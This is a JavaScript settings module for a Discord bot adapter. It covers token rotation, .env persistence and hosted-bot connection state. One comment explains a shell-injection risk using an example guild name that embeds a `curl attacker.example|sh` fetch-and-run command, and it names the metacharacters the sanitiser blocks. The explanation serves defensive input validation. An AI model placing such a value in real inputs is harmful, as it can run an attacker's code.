import { randomBytes } from "node:crypto";
import { mkdirSync, writeFileSync, chmodSync, chownSync, renameSync, rmSync, statSync, unlinkSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { discordAdapterEnabled, discordRoleMappingFromEnv } from "./adapter.js";
import { readDiscordBotApiToken } from "./routes.js";
import { updateEnvFileValues } from "../../services/envFile.js";
import { MANAGED_ENV_KEYS, HOSTED_BOT_CLIENT_SECRET_KEY, applySavedDiscordSettings, savedDiscordSettingsUnreadable } from "./managedEnv.js";
import { hostedServiceConfigured } from "./autoInvite.js";
import { hostedControlConfigured } from "./hostedControlClient.js";
import { addKeyOfConnection, clearControlKeys, connectedGuildId, controlKeySettled, controlKeysToEnd, dropPendingControlKey, dropPendingKeys, inviteOf, mintControlKey, notePendingInvite, notePendingNewer, pendingInvites, renamePendingControlKey, settleControlKey } from "./hostedControlKey.js";
import { readHostedGuildBinding } from "./guildBinding.js";
import { readHostedConnection, tokenHash } from "./hostedConnection.js";
import { addRemoval, dropRemovalsOf, newRemoval, noteNewerInvite, readRemovals, removalViews } from "./hostedRemovals.js";

const SNOWFLAKE_PATTERN = /^\d{15,21}$/;
const DEFAULT_TOKEN_FILE = "runtime/secrets/discord-adapter-token.txt";

// One queue for every function below that changes adapter state, so a check
// ("is the adapter already enabled?") and the writes that depend on it cannot
// interleave with another request's. The exported functions take the queue;
// the *Now functions assume the caller already holds it.
let stateQueue = Promise.resolve();

function withStateLock(change) {
  const result = stateQueue.then(change);
  stateQueue = result.then(() => undefined, () => undefined);
  return result;
}

// What .env says about a hosted connection, for "there is none".
const NO_CONNECTION = Object.freeze({
  [MANAGED_ENV_KEYS.hostedBotTokenShared]: "",
  [MANAGED_ENV_KEYS.hostedBotTokenSharedHash]: "",
  [MANAGED_ENV_KEYS.hostedBotConnectedGuildId]: "",
  [MANAGED_ENV_KEYS.hostedBotConnectedGuildName]: ""
});

const currentConnection = (config) => readHostedConnection(readDiscordBotApiToken(config));

// Writes the entries to .env and into the running process, which reads them from
// process.env: no container is recreated for these changes.
async function saveSettings(config, entries) {
  await updateEnvFileValues(config.repoRoot, entries);
  Object.assign(process.env, entries);
}

// Puts a new token in force, saves `entries` with it and ends the hosted connection of
// the old one. The token is staged beside its file and renamed over it once .env has
// been written, so a failure on the way leaves the old token in force.
//
// Until the rename the old token stays marked as shared and bound to its server, in
// .env too: a console that stops there starts again with a bound token. After it the
// marker names another token and no longer counts, so clearing it may fail.
async function replaceTokenNow(config, entries) {
  const token = randomBytes(32).toString("hex");
  const tokenFile = resolve(config.repoRoot, DEFAULT_TOKEN_FILE);
  const oldToken = readDiscordBotApiToken(config);
  const saved = {
    ...entries,
    [MANAGED_ENV_KEYS.tokenFile]: DEFAULT_TOKEN_FILE,
    // A token set directly would win over the file: see MANAGED_ENV_KEYS.directToken.
    [MANAGED_ENV_KEYS.directToken]: ""
  };
  // A marker from a version without the hash would otherwise pass to the new token.
  if (oldToken && process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] === "true" && !process.env[MANAGED_ENV_KEYS.hostedBotTokenSharedHash]) {
    saved[MANAGED_ENV_KEYS.hostedBotTokenSharedHash] = tokenHash(oldToken);
  }
  mkdirSync(dirname(tokenFile), { recursive: true });
  const stagedFile = `${tokenFile}.${randomBytes(6).toString("hex")}.tmp`;
  try {
    writeFileSync(stagedFile, `${token}\n`, { mode: 0o600, flag: "wx" });
    try { chmodSync(stagedFile, 0o600); } catch {}
    // Keep the existing file's owner: a rename would otherwise change it.
    try { const current = statSync(tokenFile); chownSync(stagedFile, current.uid, current.gid); } catch {}
    await updateEnvFileValues(config.repoRoot, saved);
    renameSync(stagedFile, tokenFile);
  } finally {
    rmSync(stagedFile, { force: true });
  }
  // The absolute path: readDiscordBotApiToken() opens it as it is.
  Object.assign(process.env, saved, { [MANAGED_ENV_KEYS.tokenFile]: tokenFile });
  endControlKeys(config);
  Object.assign(process.env, NO_CONNECTION);
  try {
    await updateEnvFileValues(config.repoRoot, NO_CONNECTION);
  } catch (error) {
    console.warn(`[discord] WARNING: the ended hosted bot connection could not be cleared from .env (${error.code || "write failed"}); it belongs to the old token and no longer counts.`);
  }
  return token;
}

// The keys of connections that beginHostedRemoval() has dealt with but could not put on
// file. They are not to be filed later: the owner has been told what became of them.
const decided = new Set();

// The control keys end with the connection. Those of a registration that nobody has
// ended yet go to the removals, so that the service can still be asked to end it
// (hostedUnregister.js).
function endControlKeys(config) {
  const guildId = process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] || "";
  const { connection, others } = controlKeysToEnd(config, guildId);
  const left = connection.filter(({ fingerprint }) => !filedFingerprints(config).has(fingerprint));
  if (left.length) fileRemoval(config, { trigger: "disable", guildId, guildName: process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] || guildId, keys: left });
  // Those that could not be filed stay where they are, for the next time.
  clearControlKeys(config, { keepPending: !fileAttempts(config, others) });
}

const filedFingerprints = (config) => new Set([...decided, ...readRemovals(config).flatMap(({ fingerprints }) => fingerprints)]);

// Returns whether it is on file.
function fileRemoval(config, removal) {
  try {
    addRemoval(config, newRemoval(removal));
    return true;
  } catch (error) {
    console.warn(`[discord] WARNING: a hosted bot registration that may still exist could not be put on file (${error.code || "write failed"}); it is not removed there.`);
    return false;
  }
}

function fileAttempts(config, keys) {
  const filed = filedFingerprints(config);
  return keys.filter(({ fingerprint }) => !filed.has(fingerprint))
    .map((key) => fileRemoval(config, { kind: "attempt", trigger: "attempt", guildId: key.guildId, ref: key.ref, ...inviteOf(key), keys: [key] }))
    .every(Boolean);
}

// Attempts are over here: the one named `ref`, or all. The token they sent may be in force
// still, when a server is connected with it. The service may yet complete them.
export function endHostedInvites(config, ref) {
  return withStateLock(() => {
    // Which server is connected cannot be told now, so neither can whose keys these are.
    if (savedDiscordSettingsUnreadable()) return;
    for (const key of controlKeysToEnd(config, connectedGuildId(config)).others) {
      if ((!ref || key.ref === ref) && fileAttempts(config, [key])) dropPendingKeys(config, [key]);
    }
  });
}

// An invite turned out to be for the server that is connected: its key belongs to that
// connection now, and ends with it.
export function keepKeysOfConnection(config, guildId, keys) {
  return withStateLock(() => { for (const key of keys) addKeyOfConnection(config, guildId, key); });
}

// Server-side allowlist for the persisted deployment choice -- never trust
// a request-body value verbatim into .env (same discipline as
// MANAGED_ENV_KEYS itself: the set of values this key can ever hold is
// fixed here, not derived from arbitrary caller input).
function normalizeDeploymentChoice(value) {
  return value === "hosted" || value === "self-hosted" ? value : null;
}

export function validateDiscordRoleIds(rawValue) {
  const trimmed = String(rawValue || "").trim();
  if (!trimmed) return { ok: true, roleIds: [] };
  const parts = trimmed.split(",").map((part) => part.trim()).filter(Boolean);
  const invalid = parts.filter((part) => !SNOWFLAKE_PATTERN.test(part));
  if (invalid.length) return { ok: false, error: `Invalid Discord role ID(s): ${invalid.join(", ")}. Expected 15-21 digit numeric IDs.` };
  return { ok: true, roleIds: parts };
}

export function readDiscordBotSettingsState(config) {
  const mapping = discordRoleMappingFromEnv();
  const token = readDiscordBotApiToken(config);
  const connection = readHostedConnection(token);
  return {
    enabled: discordAdapterEnabled(config),
    roleIds: {
      player: mapping.playerRoleIds,
      moderator: mapping.moderatorRoleIds,
      admin: mapping.adminRoleIds
    },
    tokenConfigured: Boolean(token),
    deploymentChoice: normalizeDeploymentChoice(process.env[MANAGED_ENV_KEYS.deploymentChoice] || null),
    hostedBotConnectedGuildId: connection.guildId || null,
    hostedBotConnectedGuildName: connection.guildName || null,
    // Servers this console has left and what the service said to it (hostedRemovals.js).
    hostedBotRemovals: removalViews(config),
    // "Connect to hosted bot" has its own, independent Discord Application
    // (Client ID/Secret/Redirect URI), deliberately NOT the console-sign-in one
    // (Settings -> Discord OAuth). The Client ID and Redirect URI are safe to
    // return (like tokenConfigured above, they are not secrets); the client
    // secret itself is never returned.
    hostedBotOAuthConfigured: Boolean(config.discordHostedBotOAuthClientId && config.discordHostedBotOAuthClientSecret && config.discordHostedBotOAuthRedirectUri),
    hostedBotOAuthClientId: config.discordHostedBotOAuthClientId || null,
    hostedBotOAuthRedirectUri: config.discordHostedBotOAuthRedirectUri || null,
    // Safe to return: a Discord client_id is not a secret (like
    // hostedBotOAuthClientId above). Lets the frontend build its "Add to
    // Discord" invite link from the real, possibly overridden backend value
    // instead of hardcoding the default a second time.
    autoInviteDiscordClientId: config.autoInviteDiscordClientId,
    // False while the hosted bot service's endpoints are not set on this
    // console (they have no built-in default); the wizard then shows a plain
    // note instead of offering a hosted action that would be refused.
    hostedServiceConfigured: hostedServiceConfigured(config),
    // Whether the service can be asked about this connection
    // (hostedRegistration.js). The page asks only then.
    hostedControlConfigured: hostedControlConfigured(config),
    // The adapter answers 503 to everybody until they are read (POST .../restart).
    settingsUnreadable: savedDiscordSettingsUnreadable()
  };
}

// Whether the adapter is on but refuses everybody, because the hosted bot is chosen and no
// server is connected (#1849). An operator's own bot is refused then, too.
export function hostedAdapterClosed(config) {
  const token = readDiscordBotApiToken(config);
  if (!token || !discordAdapterEnabled(config) || process.env[MANAGED_ENV_KEYS.deploymentChoice] !== "hosted") return false;
  return readHostedGuildBinding(token)?.guildId === "";
}

// persistHostedBotConnectedGuild: records which guild the console is connected
// to, so "Connected to hosted bot for {name}" survives a page reload instead of
// being in-memory UI state. Called by the /register route handler (server.js)
// only after mentat-backend's own response confirms the registration
// succeeded.
//
// guildId is the OAuth-verified id already checked against the caller's
// owned-guild set by the route handler before this is ever called --
// nothing here re-derives authorization from it. guildName is a caller-
// supplied display label ONLY (the request body's `guildName`, sent by
// DiscordBotSection's own guild picker, which got it from the same
// OAuth-verified owned-guilds list) -- it is never used for any
// authorization decision, only rendered back as plain text, so this
// deliberately does not attempt to independently re-verify it against
// Discord. Trimmed and length-capped (Discord's own guild-name limit is
// 100 characters) before being written, same defensive-input discipline as
// validateDiscordRoleIds() above -- free text from an external service
// should never be written to .env unbounded.
// guildName is attacker-controllable free text (any Discord user who owns a
// guild picks its display name) and is written to .env, which
// runtime/scripts/start-all.sh (and sibling scripts) `. ./.env` inside
// `set -a; ...; set +a`: a real bash *source*, not a passive read. A name such
// as `Evil$(curl attacker.example|sh)Server` written into a double-quoted .env
// line would run as a shell command with the script's privileges, and the
// attacker is any Discord user with Manage Server permission in a guild the
// operator owns or administers, not the operator. envFile.js's quoteEnv() only
// escapes '"', '\' and control characters, so it cannot be relied on alone.
// This is therefore an ALLOWLIST rather than a blocklist: the value is
// display-only (never used for authorization, see this function's own
// callers), so keeping only Unicode letters, digits, a literal space and a
// small set of safe punctuation excludes every shell metacharacter (`$`,
// backtick, parens, brackets, braces, quotes, `;`, `|`, `&`, `<`, `>`, `\`,
// `=`, `~`, `*`) by construction, not by name.
//
// The whitespace in the allowlist is a literal space, not `\s`: in a JS regex
// `\s` also matches \n, \r, \t, \v, \f and the Unicode line and paragraph
// separators U+2028/U+2029. Bash sourcing does not turn quoteEnv()'s
// JSON-escaped "\n" back into a real newline, but Docker Compose's separate
// .env parser (used for ${VAR} interpolation in docker-compose.web.yml) does,
// so every control character has to be rejected, not just shell
// metacharacters.
function sanitizeEnvDisplayValue(value) {
  return value.replace(/[^\p{L}\p{N} .,'!?_-]/gu, "");
}

//
// controlKeyRef names the control key this registration carried, if any. The
// result's `controlKey` then says what became of it (see settleControlKey).
//
// sharedWith is what markHostedBotTokenShared() returned for the token that went out.
// With another token in force, or none, the server is not stored: the connection
// belongs to a token that no longer works.
export function persistHostedBotConnectedGuild(config, guild) {
  return withStateLock(() => persistConnectedGuildNow(config, guild));
}

async function persistConnectedGuildNow(config, { guildId, guildName, controlKeyRef, sharedWith } = {}) {
  const safeGuildId = String(guildId || "").trim();
  const safeGuildName = sanitizeEnvDisplayValue(String(guildName || "").trim()).slice(0, 100) || safeGuildId;
  if (!safeGuildId) return { ok: false };
  if (sharedWith !== undefined) {
    const token = readDiscordBotApiToken(config);
    if (!token || !discordAdapterEnabled(config) || !readHostedConnection(token).shared || tokenHash(token) !== sharedWith) return { ok: false, reason: "token_replaced" };
  }
  // A poll that repeats an earlier confirmation; another server may be connected since.
  if (controlKeyRef && controlKeySettled(config, controlKeyRef)) return { ok: true, controlKey: "kept" };
  const before = currentConnection(config);
  await saveSettings(config, {
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildId]: safeGuildId,
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildName]: safeGuildName
  });
  dropRemovalsOf(config, safeGuildId);
  // A console has one connection: the service is asked to end that of another server.
  if (before.guildId && before.guildId !== safeGuildId) {
    const keys = controlKeysToEnd(config, before.guildId).connection;
    fileRemoval(config, { trigger: "other_server", guildId: before.guildId, guildName: before.guildName || before.guildId, keys, ...(keys.length ? {} : { state: "not_asked", reason: "no_key" }) });
  }
  const controlKey = settleControlKey(config, safeGuildId, controlKeyRef);
  return controlKeyRef ? { ok: true, controlKey } : { ok: true };
}

// Forgets the connected server without changing the token.
export function clearHostedBotConnectedGuild(config) {
  return withStateLock(() => clearConnectedGuildNow(config));
}

async function clearConnectedGuildNow(config) {
  await updateEnvFileValues(config.repoRoot, { [MANAGED_ENV_KEYS.hostedBotConnectedGuildId]: "", [MANAGED_ENV_KEYS.hostedBotConnectedGuildName]: "" });
  endControlKeys(config);
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] = "";
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] = "";
  return { ok: true };
}

// The first step of ending a hosted connection: puts its removal on file, before the
// service is asked. Returns { removal, saved }; removal is null without a connection.
// localOnly: the service is not asked, and no key is kept.
export function beginHostedRemoval(config, { trigger, localOnly = false, now }) {
  return withStateLock(() => {
    const guildId = process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] || "";
    if (!guildId) {
      if (localOnly) clearControlKeys(config);
      return { removal: null, saved: true };
    }
    const { connection, others } = controlKeysToEnd(config, guildId);
    const keys = localOnly ? [...connection, ...others] : connection;
    const removal = newRemoval({
      trigger, guildId, guildName: process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] || guildId, keys, local: trigger, now,
      ...(localOnly ? { state: "local_only" } : keys.length ? {} : { state: "not_asked", reason: "no_key" })
    });
    try {
      return { removal: addRemoval(config, removal), saved: true };
    } catch (error) {
      console.warn(`[discord] WARNING: the removal of a hosted bot connection could not be put on file (${error.code || "write failed"}); it is not tried again if it fails now.`);
      for (const fingerprint of removal.fingerprints) decided.add(fingerprint);
      return { removal, saved: false };
    }
  });
}

// The control key for one registration ({ registerUrl, consoleUrl, adapterToken }),
// saved before it is sent: { ref, key }, or null when none is to be sent. The next
// two follow it through an auto-invite.
export function mintHostedControlKey(config, registration) {
  return withStateLock(() => mintControlKey(config, registration));
}

export function followHostedControlKey(config, from, to, confirmationId, at = Date.now()) {
  return withStateLock(() => {
    // Before the rename: the others are the ones that it may have replaced.
    if (confirmationId) noteOtherInvites(config, at);
    renamePendingControlKey(config, from, to, confirmationId, at);
  });
}

// An invite has returned. Every other one that is known here may have been replaced by it.
export function noteOtherInvites(config, at) {
  notePendingNewer(config, at);
  noteNewerInvite(config, at);
}

// The service said that this invite still waits for the owner. askedAt: when it was asked,
// because a newer invite may have returned before the answer did.
export function hostedInviteHeard(config, ref, askedAt) {
  return withStateLock(() => notePendingInvite(config, ref, { heardAt: askedAt, goneAt: undefined }));
}

// The service said that it does not know this invite. The first time counts.
export function hostedInviteGone(config, ref) {
  return withStateLock(() => {
    if (!pendingInvites(config).find((invite) => invite.ref === ref)?.goneAt) notePendingInvite(config, ref, { goneAt: Date.now() });
  });
}

export function dropHostedControlKey(config, ref) {
  return withStateLock(() => dropPendingControlKey(config, ref));
}

// Records a connection the hosted bot service reports as confirmed. Refused once
// the token that service was given has been replaced or deleted: the connection
// would be shown although it can no longer work. guild.sharedWith says which token the
// attempt itself sent.
export function confirmHostedBotConnection(config, guild) {
  return withStateLock(() => currentConnection(config).shared
    ? persistConnectedGuildNow(config, guild)
    : { ok: false, reason: "token_replaced" });
}

// markHostedBotTokenShared: call before the current token is sent to the
// hosted bot service, so that it can be replaced later even if the console
// stops while the request is in flight. `token` is the one that will be sent: the call
// rejects with TOKEN_REPLACED when another is in force by now. Returns its hash.
export function markHostedBotTokenShared(config, token) {
  return withStateLock(async () => {
    const current = readDiscordBotApiToken(config);
    if (token !== undefined && token !== current) throw Object.assign(new Error("The adapter token was replaced."), { code: "TOKEN_REPLACED" });
    const sharedHash = tokenHash(current);
    await saveSettings(config, { [MANAGED_ENV_KEYS.hostedBotTokenShared]: "true", [MANAGED_ENV_KEYS.hostedBotTokenSharedHash]: sharedHash });
    return sharedHash;
  });
}

// revokeUnconfirmedHostedBotToken: a connection attempt ended without a
// confirmed connection, so the token it shared is replaced. An already
// confirmed connection keeps its token.
//
// An adapter that only the hosted setup turned on (recorded when it did, hosted
// choice, no role IDs mapped, nothing connected) is switched off again, so the wizard starts over
// at step 1 instead of showing a bot that is enabled but connected to nothing.
// An adapter with roles mapped stays enabled: the operator set that up.
// Returns { tokenReplaced, disabled }.
//
// sharedWith is the hash of the token that the ended attempt sent: the token of a newer
// attempt is then left alone. null: not known any more, so it is not the one in force.
// undefined: whichever attempt is open.
export function revokeUnconfirmedHostedBotToken(config, sharedWith) {
  return withStateLock(async () => {
    const token = readDiscordBotApiToken(config);
    const { shared, guildId } = readHostedConnection(token);
    if (!shared || guildId || (sharedWith !== undefined && sharedWith !== tokenHash(token))) return { tokenReplaced: false, disabled: false };
    await regenerateTokenNow(config);
    const disabled = enabledOnlyByHostedSetup(config);
    if (disabled) await disableAdapterNow(config);
    return { tokenReplaced: true, disabled };
  });
}

function enabledOnlyByHostedSetup(config) {
  if (!discordAdapterEnabled(config)) return false;
  // Recorded when the hosted setup turned the adapter on; an adapter that an operator
  // enabled themselves, before choosing the hosted bot, is not undone here.
  if (process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] !== "true") return false;
  if (normalizeDeploymentChoice(process.env[MANAGED_ENV_KEYS.deploymentChoice] || null) !== "hosted") return false;
  const { playerRoleIds, moderatorRoleIds, adminRoleIds, ownerRoleIds } = discordRoleMappingFromEnv();
  return playerRoleIds.length + moderatorRoleIds.length + adminRoleIds.length + ownerRoleIds.length === 0;
}

// Switching to self-hosted ends any hosted bot connection and makes the adapter the
// operator's own. A token the hosted service has been given is replaced, in the same
// change as the choice; either way the connection shown in the console is cleared. Any
// trace of a connection is enough: a release that does not know the hash leaves an old one
// beside the marker for its own token.
// Returns whether the token was replaced.
async function leaveHostedBotNow(config, entries) {
  const all = { ...entries, [MANAGED_ENV_KEYS.deploymentChoice]: "self-hosted", [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: "" };
  if (Object.keys(NO_CONNECTION).some((key) => process.env[key])) {
    await regenerateTokenNow(config, all);
    return true;
  }
  await updateEnvFileValues(config.repoRoot, { ...all, ...NO_CONNECTION });
  endControlKeys(config);
  Object.assign(process.env, all, NO_CONNECTION);
  return false;
}

// enableDiscordBotAdapter: validates role IDs, generates a fresh token ("Enable"
// always overwrites, never conditionally reuses an abandoned manual attempt's
// file), and writes the secret file and every managed .env key through
// replaceTokenNow(). Returns the plaintext token so the route handler can hand
// it to the frontend exactly once, immediately after generation;
// readDiscordBotSettingsState() never returns it on later reads, since the
// token file's own content is the only persistent copy.
export function enableDiscordBotAdapter(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => enableAdapterNow(config, roleIdsByTier, options));
}

async function enableAdapterNow(config, roleIdsByTier, options) {
  const entries = {
    [MANAGED_ENV_KEYS.enabled]: "true",
    // Whether this enable is the hosted setup's own (options.byHostedSetup): an
    // enable by the operator clears the record.
    [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: options.byHostedSetup ? "true" : "",
    ...roleEntries(roleIdsByTier)
  };
  // Only persist deploymentChoice when a valid value was supplied; an
  // omitted or invalid value leaves whatever was already persisted untouched
  // instead of clobbering it with an empty string.
  const normalizedChoice = normalizeDeploymentChoice(options.deploymentChoice);
  if (normalizedChoice) entries[MANAGED_ENV_KEYS.deploymentChoice] = normalizedChoice;
  const token = await replaceTokenNow(config, entries);
  return { ok: true, tokenFile: DEFAULT_TOKEN_FILE, token };
}

const roleEntries = (roleIdsByTier) => ({
  [MANAGED_ENV_KEYS.player]: (roleIdsByTier.player || []).join(","),
  [MANAGED_ENV_KEYS.moderator]: (roleIdsByTier.moderator || []).join(","),
  [MANAGED_ENV_KEYS.admin]: (roleIdsByTier.admin || []).join(",")
});

// disableDiscordBotAdapter: the counterpart to enableDiscordBotAdapter()
// above, returning the feature to "never configured". Fully resets every
// MANAGED_ENV_KEYS value this feature owns, rather than a soft toggle that
// leaves the old token/role IDs/choice sitting around, so an operator who
// disables and later re-enables goes through the wizard from a clean step 1,
// as on a fresh install.
export function disableDiscordBotAdapter(config) {
  return withStateLock(() => disableAdapterNow(config));
}

async function disableAdapterNow(config) {
  const repoRoot = config.repoRoot;
  const tokenFile = resolve(repoRoot, DEFAULT_TOKEN_FILE);
  // Best-effort: the token file may already be missing (never enabled, or a
  // manual DUNE_DISCORD_ADAPTER_TOKEN_FILE override pointing elsewhere) --
  // disabling must still succeed either way.
  try { unlinkSync(tokenFile); } catch {}

  const entries = {
    ...NO_CONNECTION,
    [MANAGED_ENV_KEYS.enabled]: "false",
    [MANAGED_ENV_KEYS.directToken]: "",
    ...roleEntries({}),
    [MANAGED_ENV_KEYS.deploymentChoice]: "",
    [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: ""
  };
  await updateEnvFileValues(repoRoot, entries);
  // Any hosted-bot registration was keyed to the token just deleted.
  endControlKeys(config);
  Object.assign(process.env, entries);
  return { ok: true };
}

// revertHostedBotSetup: undoes what a failed one-click connection attempt
// changed on its own: an adapter it enabled is disabled again and the token it
// minted is deleted, and a deployment choice it switched is put back. Role IDs
// are left alone. Anything changed by someone else since is left as it is.
export function revertHostedBotSetup(config, setup) {
  return withStateLock(() => revertHostedBotSetupNow(config, setup));
}

async function revertHostedBotSetupNow(config, { mintedToken = "", choiceChanged = false, previousChoice = null } = {}) {
  const disabled = Boolean(mintedToken) && readDiscordBotApiToken(config) === mintedToken;
  const choiceRestored = choiceChanged && process.env[MANAGED_ENV_KEYS.deploymentChoice] === "hosted";
  const entries = {};
  if (disabled) {
    // Delete the token first: if the .env write below fails, no credential is
    // left behind.
    unlinkSync(resolve(config.repoRoot, DEFAULT_TOKEN_FILE));
    if (!process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId]) clearControlKeys(config);
    entries[MANAGED_ENV_KEYS.enabled] = "false";
    entries[MANAGED_ENV_KEYS.hostedBotTokenShared] = "";
    entries[MANAGED_ENV_KEYS.hostedBotTokenSharedHash] = "";
    entries[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = "";
  }
  if (choiceRestored) entries[MANAGED_ENV_KEYS.deploymentChoice] = normalizeDeploymentChoice(previousChoice) || "";
  if (disabled || choiceRestored) {
    // The running console is put back even if .env cannot be written.
    Object.assign(process.env, entries);
    await updateEnvFileValues(config.repoRoot, entries);
  }
  return { disabled, choiceRestored };
}

// updateDiscordBotRoleIds: writes ONLY the 3 role-ID env keys, via the
// same atomic updateEnvFileValues() call, and never touches the token file
// or the enabled flag. This is deliberately a separate function from
// enableDiscordBotAdapter() above, not a code path inside it -- an admin
// editing role IDs on an already-enabled adapter must never, as a side
// effect, mint a fresh token and silently break the live bot: the frontend's
// "Save Role IDs" button would otherwise rotate the token on every role-ID
// edit.
export function updateDiscordBotRoleIds(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => updateRoleIdsNow(config, roleIdsByTier, options));
}

async function updateRoleIdsNow(config, roleIdsByTier, options) {
  const entries = roleEntries(roleIdsByTier);
  // Same only-write-when-valid rule as enableDiscordBotAdapter() above.
  const normalizedChoice = normalizeDeploymentChoice(options.deploymentChoice);
  // This is the function the frontend's Save Role IDs button calls (see
  // DiscordBotSection.tsx's handleUpdateRoleIds), so it is also a path an operator
  // takes to switch an already-connected console back to "self-hosted".
  if (normalizedChoice === "self-hosted") return await leaveHostedBotNow(config, entries) ? { ok: true, tokenReplaced: true } : { ok: true };
  if (normalizedChoice) entries[MANAGED_ENV_KEYS.deploymentChoice] = normalizedChoice;
  await saveSettings(config, entries);
  return { ok: true };
}

// setDeploymentChoice: persists deploymentChoice server-side the moment the
// operator picks "Hosted bot", BEFORE role IDs are entered or the adapter is
// enabled, so /oauth/start's deploymentChoice gate passes in time for "Add bot
// to Discord" (step 1, ahead of role config). Deliberately the smallest
// possible write: only this one key, no role IDs, no token, and no restart --
// nothing about the live adapter's runtime behavior depends on it (it only
// gates the hosted-bot OAuth routes, which read it from process.env, mirrored
// below like every other setter in this file).
export function setDeploymentChoice(config, choice) {
  return withStateLock(() => setDeploymentChoiceNow(config, choice));
}

async function setDeploymentChoiceNow(config, choice) {
  const normalizedChoice = normalizeDeploymentChoice(choice);
  if (!normalizedChoice) return { ok: false };
  if (normalizedChoice === "self-hosted") return await leaveHostedBotNow(config, {}) ? { ok: true, tokenReplaced: true } : { ok: true };
  await saveSettings(config, { [MANAGED_ENV_KEYS.deploymentChoice]: normalizedChoice });
  return { ok: true };
}

// regenerateDiscordBotToken: rewrites the token FILE's content (read fresh on
// every request by readDiscordBotApiToken(), so no restart is needed), and also
// clears any direct DUNE_DISCORD_ADAPTER_TOKEN value in .env (see
// MANAGED_ENV_KEYS.directToken's comment: otherwise an operator who set that
// var manually would be shown a fresh token that never becomes authoritative,
// because the untouched direct var still wins in readDiscordBotApiToken()'s
// precedence order).
//
// It also (re-)writes the token FILE PATH key (DUNE_DISCORD_ADAPTER_TOKEN_FILE)
// to DEFAULT_TOKEN_FILE, the path the fresh token was just written to. Without
// that, an operator whose .env has ONLY the legacy DUNE_BOT_API_TOKEN_FILE (a
// documented manual-setup path that predates this feature) would be shown a
// fresh token that readDiscordBotApiToken() (routes.js) never uses to
// authenticate: its precedence chain only reaches DUNE_BOT_API_TOKEN_FILE
// AFTER DUNE_DISCORD_ADAPTER_TOKEN_FILE, so the untouched legacy path would
// keep pointing at the old token. Writing the same value on every call is
// idempotent, and the in-process mirror below makes it authoritative in THIS
// process immediately.
//
// Returns the plaintext token for the same one-time-display reason as
// enableDiscordBotAdapter() above.
export function regenerateDiscordBotToken(config) {
  return withStateLock(() => regenerateTokenNow(config));
}

async function regenerateTokenNow(config, entries = {}) {
  return { ok: true, token: await replaceTokenNow(config, entries) };
}

// Re-reads the saved settings into the running console, in the same queue as
// the writes above.
export function reloadDiscordBotSettings(config) {
  return withStateLock(() => {
    applySavedDiscordSettings(config.repoRoot);
    config.discordHostedBotOAuthClientId = process.env.DISCORD_HOSTED_BOT_OAUTH_CLIENT_ID || "";
    config.discordHostedBotOAuthRedirectUri = process.env.DISCORD_HOSTED_BOT_OAUTH_REDIRECT_URI || "";
    const secret = String(process.env[HOSTED_BOT_CLIENT_SECRET_KEY] || "").trim();
    if (secret) config.discordHostedBotOAuthClientSecret = secret;
    return { ok: true };
  });
}

// applyDiscordBotEnableRequest: the token-safe entry point for the /enable
// route. enableDiscordBotAdapter() always mints a fresh token, whether or not
// the adapter was already enabled. /enable is gated by updates:apply
// (owner-only in the shipped policy, though an operator could widen it), while
// token regeneration is scoped to the owner-only
// settings:discord-bot-regenerate-token action because rotation is disruptive
// and irreversible; a repeat POST to /enable (for example the frontend's
// "Save" on an already-enabled adapter) must not silently re-mint the live
// token.
//
// Once the adapter is enabled, the request goes through
// updateDiscordBotRoleIds() (the token-safe function) instead, so repeat calls
// to /enable behave like /role-ids: safe, idempotent, no token rotation. A
// first-time enable (from disabled) goes through enableDiscordBotAdapter() and
// mints a token. tokenMinted tells the route handler whether to include
// `token` in its response.
export function applyDiscordBotEnableRequest(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => applyEnableRequestNow(config, roleIdsByTier, options));
}

async function applyEnableRequestNow(config, roleIdsByTier, options) {
  if (discordAdapterEnabled(config)) {
    const result = await updateRoleIdsNow(config, roleIdsByTier, options);
    return { ok: result.ok, tokenMinted: false, ...(result.tokenReplaced ? { tokenReplaced: true } : {}) };
  }
  const result = await enableAdapterNow(config, roleIdsByTier, options);
  return { ok: result.ok, tokenMinted: true, token: result.token, tokenFile: result.tokenFile };
}

// discordAdminRoleIdsChanged: order-independent set comparison used by
// the /enable and /role-ids route handlers to decide whether a request
// is attempting to change which Discord roles map to the "admin"
// bot-command tier. Per policy.js, that tier grants nearly every
// non-self-scoped bot capability, so a request that changes it must not be
// open to an admin-tier console operator granting Discord-bot-admin
// capability to an arbitrary Discord role. A request that only touches
// player/moderator role IDs (this returns false) is not subject to that extra
// check.
export function discordAdminRoleIdsChanged(currentAdminRoleIds, requestedAdminRoleIds) {
  const current = new Set((currentAdminRoleIds || []).map(String));
  const requested = new Set((requestedAdminRoleIds || []).map(String));
  if (current.size !== requested.size) return true;
  for (const id of requested) {
    if (!current.has(id)) return true;
  }
  return false;
}
